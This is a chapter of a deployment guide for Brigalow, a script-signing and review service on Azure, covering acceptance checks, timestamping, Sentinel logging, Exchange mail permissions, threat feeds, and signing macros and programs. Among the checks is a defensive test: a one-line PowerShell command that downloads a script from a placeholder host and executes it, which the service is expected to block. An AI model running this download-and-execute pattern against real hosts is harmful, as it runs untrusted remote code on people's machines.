# Azure Deployment Guide 10 - Check it works

## 10.1 Checks to do before you tell anyone

You need two accounts: one that can submit and one that can approve. Add them to the groups from section 6.2, or give them roles on Brigalow’s **Users** page.

| Check | How | You should see |
|----|----|----|
| It’s healthy | Open `/healthz` | `"status":"ok"` |
| Strangers are kept out | Open the site from a phone on mobile data | Access denied. With `--internal`, the page doesn’t load |
| A person reads every script | Upload one that only prints text | **Needs review**, and “Your organisation has a person read every script” |
| A risky script waits | Upload `Restart-Service Spooler` | **Needs review** |
| You can’t approve your own | Open it as the person who uploaded it | No approve button, and a reason why |
| Someone else can | Sign in as a different approver | It’s signed after they approve |
| A rejection explains itself | Reject one with a reason | The author sees the reason, name and time |
| A dangerous script is blocked | Upload the test script below | **Blocked**, naming the line |
| Windows accepts it | Run a signed script on a computer that trusts your certificate | `Valid`, and it runs |
| Windows notices changes | Add a space to a signed script and check it | `HashMismatch` |
| The vault’s log is recording | Wait 20 minutes after the install. In the workspace, choose **Logs** and run `AZKVAuditLogs` | Entries with addresses in Brigalow’s own network. They start with `10.60.` unless you chose another with `--network` |

This is what a signed script looks like:

![A signed script, ready to download](images/signed.png)

*Figure 1. A signed script, ready to download*

This is what you see when you check it and run it on Windows 11:

![Windows says a signed script is valid, and runs it](images/group-policy-check-and-run.png)

*Figure 2. Windows says a signed script is valid, and runs it*

This test script is safe, because the address doesn’t exist, but Brigalow should block it:

``` powershell
Invoke-Expression (Invoke-WebRequest "https://example.invalid/setup.ps1").Content
```

![A blocked script. The page names the line that caused it](images/blocked.png)

*Figure 3. A blocked script. The page names the line that caused it*

## 10.2 Add timestamps

Without timestamps, every signature stops working when the certificate expires.

1.  Choose a timestamp service that uses HTTPS and always signs with the same certificate. Sectigo’s works. Microsoft’s switches between several, so Brigalow refuses it.

2.  Make a folder in `$W` with three files:

    | File         | Contents                           |
    |--------------|------------------------------------|
    | `url`        | The service’s HTTPS address        |
    | `signer.pem` | The certificate it signs with      |
    | `root.pem`   | The root that certificate leads to |

    Each `.pem` holds one certificate and nothing else.

3.  Add `--tsa "$W/<folder>"` to `$W/app-command` and run it.

4.  Create two new policies with `"timestamp": "required"`, and add `--policies` with their names.

**Name a second service as well.** If the only one is away, files wait, and what builds send fails.

1.  Choose another provider. Two addresses of one provider are often away together.
2.  Make a second folder with the same three files, and add `--tsa` again, after the first: `--tsa "$W/<folder>" --tsa "$W/<second folder>"`. Run `app-command`.
3.  If a firewall limits what Brigalow can reach, have the new address allowed. Otherwise you only find out when the first one is away.
4.  Make sure your computers trust the second service’s root certificate too.

Brigalow asks the first one, and the next one when it doesn’t answer. The **Audit log** says which service each timestamp came from. `docs/guides/timestamps.md` in the repository says how to try the second one, and what to do if a service answers wrongly.

## 10.3 Send the audit log to Microsoft Sentinel

![How audit entries reach Microsoft Sentinel](images/azure-logging.png)

*Figure 4. How audit entries reach Microsoft Sentinel*

Brigalow signs in as its managed identity and sends each entry to a **data collection endpoint**. A **data collection rule** checks who’s sending, then puts it in the table. There’s no password or key.

1.  Add `--sentinel` to `$W/app-command` and run it. This creates the endpoint, the rule and a table called `Brigalow_CL`, and gives only Brigalow permission to use the rule.

2.  In the Azure portal, turn on Microsoft Sentinel for the workspace.

3.  In Brigalow, open **Sentinel** and choose **Send a test entry**.

4.  In the workspace, choose **Logs** and run:

    ```kusto
    Brigalow_CL | where Action == "siem.tested"
    ```

It can take a few minutes the first time.

![The Sentinel page once it’s connected](images/siem.png)

*Figure 5. The Sentinel page once it’s connected*

## 10.4 Send email

![How a reviewer hears about a script](images/mail-flow.png)

*Figure 6. How a reviewer hears about a script*

You need a mailbox, an Exchange administrator, and Brigalow installed in Azure. These steps are for a mailbox in the same Microsoft Entra tenant as Brigalow. If yours is in another one, such as when email and Azure belong to different organisations, follow the next section instead.

1.  Create a shared mailbox, such as `brigalow@example.gov.au`.

2.  In a working session, get the two IDs Exchange needs:

    ``` bash
    echo "AppId:    $(output identityClientId)"
    echo "ObjectId: $(output identityPrincipalId)"
    ```

3.  Ask an Exchange administrator to run this in Exchange Online PowerShell. It lets Brigalow send from that mailbox and no other:

    ``` powershell
    Connect-ExchangeOnline
    New-ServicePrincipal -AppId <AppId> -ObjectId <ObjectId> -DisplayName "Brigalow"
    New-ManagementScope -Name "Brigalow mailbox" -RecipientRestrictionFilter "Alias -eq 'brigalow'"
    New-ManagementRoleAssignment -App <ObjectId> -Role "Application Mail.Send" -CustomResourceScope "Brigalow mailbox"
    Test-ServicePrincipalAuthorization -Identity <ObjectId> -Resource brigalow@example.gov.au
    ```

    The last command should show `Application Mail.Send` with **InScope** as `True`. Run it again with someone else’s mailbox. It should say `False`.

    **Don’t also give Brigalow the `Mail.Send` permission in Entra ID.** The two add together, and that one covers every mailbox in your organisation.

4.  Add these to `$W/app-command`, then run it:

    ``` bash
    --email-from brigalow@example.gov.au --time-zone Australia/Sydney
    ```

5.  In Brigalow, open **Email** and choose **Send me a test email**.

Exchange can take between 30 minutes and 2 hours to notice a new permission. Until then, the page says Brigalow isn’t allowed to send from the mailbox. It keeps trying.

![The Email page once it’s working](images/email.png)

*Figure 7. The Email page once it’s working*

## 10.5 Send email from another tenant

A managed identity only works in its own tenant. So you register a small app that trusts it, and the other tenant approves that app. There’s still no password: the app has none, and only Brigalow’s identity can use it.

**In Brigalow’s tenant**

1.  In a working session, register the app. It needs no permissions of its own:

    ``` bash
    MAIL_APP=$(az ad app create --display-name "Brigalow email" --sign-in-audience AzureADMultipleOrgs --query appId -o tsv)
    az ad app federated-credential create --id "$MAIL_APP" --parameters "{
      \"name\": \"brigalow\",
      \"issuer\": \"https://login.microsoftonline.com/$(az account show --subscription "$S" --query tenantId -o tsv)/v2.0\",
      \"subject\": \"$(output identityPrincipalId)\",
      \"audiences\": [\"api://AzureADTokenExchange\"]}"
    echo "$MAIL_APP"
    ```

**In the mailbox’s tenant**

2.  Create a shared mailbox, such as `brigalow@example.gov.au`.

3.  An administrator signs in to that tenant with the Azure CLI and approves the app. This prints the ID Exchange needs:

    ``` bash
    az login --tenant <the mailbox's tenant ID> --allow-no-subscriptions
    az ad sp create --id <app ID from step 1> --query id -o tsv
    ```

4.  An Exchange administrator runs the PowerShell commands from the section above. For `<AppId>`, use the app ID from step 1. For `<ObjectId>`, use the ID from step 3 here. **Don’t use the managed identity’s IDs,** because that tenant doesn’t know them.

**Back in the working session**

5.  Add these to `$W/app-command`, then run it:

    ``` bash
    --email-from brigalow@example.gov.au --time-zone Australia/Sydney \
    --email-tenant <the mailbox's tenant ID> --email-app <app ID from step 1>
    ```

6.  In Brigalow, open **Email** and choose **Send me a test email**.

To stop Brigalow sending, the mailbox’s tenant can delete the app from its **Enterprise applications** at any time.

## 10.6 Check scripts against threat lists

![How threat lists are used](images/threat-flow.png)

*Figure 8. How threat lists are used*

1.  Ask the feed’s owner for the address of one collection, which ends in `/collections/<id>/`, and a username and password or a token.

2.  In a working session, put the password or token in Key Vault. The command asks you to type it, so it isn’t saved in your command history:

    ``` bash
    deploy --stage feed-password --feed "Example CERT"
    ```

3.  Create `$W/threat-feeds.json`. Add more entries to the list for more feeds:

    ``` json
    [
      {
        "name": "Example CERT",
        "url": "https://taxii.example/api/collections/91a7b528-80eb-42ed-a74d-c6fbd5a26116/",
        "username": "agency",
        "password": "key-vault"
      }
    ]
    ```

    Write `key-vault` exactly as shown. It says where the password is, and the file must never hold the password itself. The name has to match step 2. For a token, leave out `username`. For an open feed, leave out both.

4.  Add `--threat-feeds "$W/threat-feeds.json"` to `$W/app-command`, then run it.

5.  In Brigalow, open **Threat lists**. A feed shows when it was last updated once it has loaded. A large one can take a few minutes the first time.

**To change the password later,** run step 2 again. Brigalow reads it from Key Vault each time it updates the list, so there’s nothing to restart.

![The Threat lists page](images/threats.png)

*Figure 9. The Threat lists page*

## 10.7 Accept Office files with macros

People can then upload Word, Excel and PowerPoint files, and a reviewer reads every macro before it’s signed.

1.  Add `--macros` to `$W/app-command` and run it. Leave it there.
2.  On the **Users** page, check who can upload Office files. Anyone who could already upload every type of file can upload these too.

**To have more people approve macros than scripts,** make a policy for them and add `--macro-policy` with its name. Guide 3 in the *Administrator Guide* says how it works.

![The Scripts page when Office files are turned on](images/macro-scripts.png)

*Figure 10. The Scripts page when Office files are turned on*

> **Warning:** We’ve tested signed files in Office 2024, and in Excel in Microsoft 365 Apps. Do the test in SOP 19 with your own version before anyone relies on it.

## 10.8 Accept programs and installers

People can then upload `.exe`, `.dll`, `.ocx` and `.msi` files of up to 50 MB each. They have to say where each one came from, and a reviewer decides on every one.

1.  Add `--programs` to `$W/app-command` and run it. If you use `--macros`, keep that too.
2.  On the **Users** page, check who can upload programs and installers. Anyone who could already upload every type of file can upload these too.
3.  Do the test in SOP 20 before anyone relies on it.

**To have two people approve each program, and one each script:**

1.  On **Policies**, create a policy for uploads such as `programs-review`, with 2 approvers.
2.  Add `--program-policy programs-review` to `$W/app-command` and run it. Leave it there. A later run without it stops and tells you, because one person could then approve a program.

The command stops before it changes anything if the name is the automatic policy’s, or `--programs` isn’t there. It can’t see whether the policy exists. **Policies** says so if it doesn’t, and programs can’t be signed until it’s fixed.

![The Scripts page when Office files and programs are both turned on](images/program-upload.png)

*Figure 11. The Scripts page when Office files and programs are both turned on*

> **Warning:** **Signing programs doesn’t stop unsigned ones.** Windows doesn’t check a program’s signature by itself. In our test, unsigned and altered programs still ran until App Control was on. We saw the same on Windows Server 2025 and Windows 11.
